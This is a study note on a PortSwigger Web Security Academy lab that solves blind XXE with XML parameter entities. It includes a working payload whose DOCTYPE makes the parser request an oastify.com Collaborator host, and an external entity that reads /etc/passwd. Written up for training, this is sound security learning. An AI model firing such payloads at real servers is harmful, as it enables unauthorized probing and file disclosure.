# Lab: Blind XXE with out-of-band interaction via XML parameter entities

[https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction-using-parameter-entities](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction-using-parameter-entities)

- This lab is solved by using a parameter entity so the parser makes an out-of-band HTTP/DNS request to your Burp Collaborator domain, bypassing the filter on regular external entities and confirming blind XXE.

## Why regular entities fail

- The app blocks standard external entities like `<!ENTITY xxe SYSTEM "file:///etc/passwd">`, so payloads using `&xxe;` in `productId` are stripped or rejected.

- You therefore see no file contents and no external interaction even if the parser is otherwise vulnerable.

## Correct parameter-entity payload

- Use a parameter entity (note the `%` before the name) and expand it inside the DOCTYPE itself, not in `productId`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [<!ENTITY % xxe SYSTEM "http://x1zekgly99tzjbabtvwzi0xqiho8ca0z.oastify.com"> %xxe; ]>
<stockCheck><productId>1</productId><storeId>2</storeId></stockCheck>
```

- Replace `BURP-COLLABORATOR-SUBDOMAIN` with an inserted Collaborator payload (or your `oastify.com` subdomain in a non-Academy environment).

- Here, `%xxe;` is expanded while parsing the DTD, causing the server to resolve and request your URL even though no normal `&xxe;` entity appears in the body.


## Steps to complete the lab

- Intercept the “Check stock” request, replace the DOCTYPE and body with the parameter-entity payload above, and send it.

- Open the Burp Collaborator tab and click “Poll now”; DNS and HTTP interactions from the lab server to your Collaborator domain confirm blind XXE via parameter entities and solve the lab.

## Related
- [[XML-eXternal-entity(XXE)-Injection]] — parent concept and methodology
- [[Lab-Blind-XXE-with-out-of-band-interaction]] — base OOB blind-XXE lab
- [[Lab-Exploiting-blind-XXE-to-exfiltrate-data-using-a-malicious-external-DTD]] — DTD-based data exfiltration follow-up
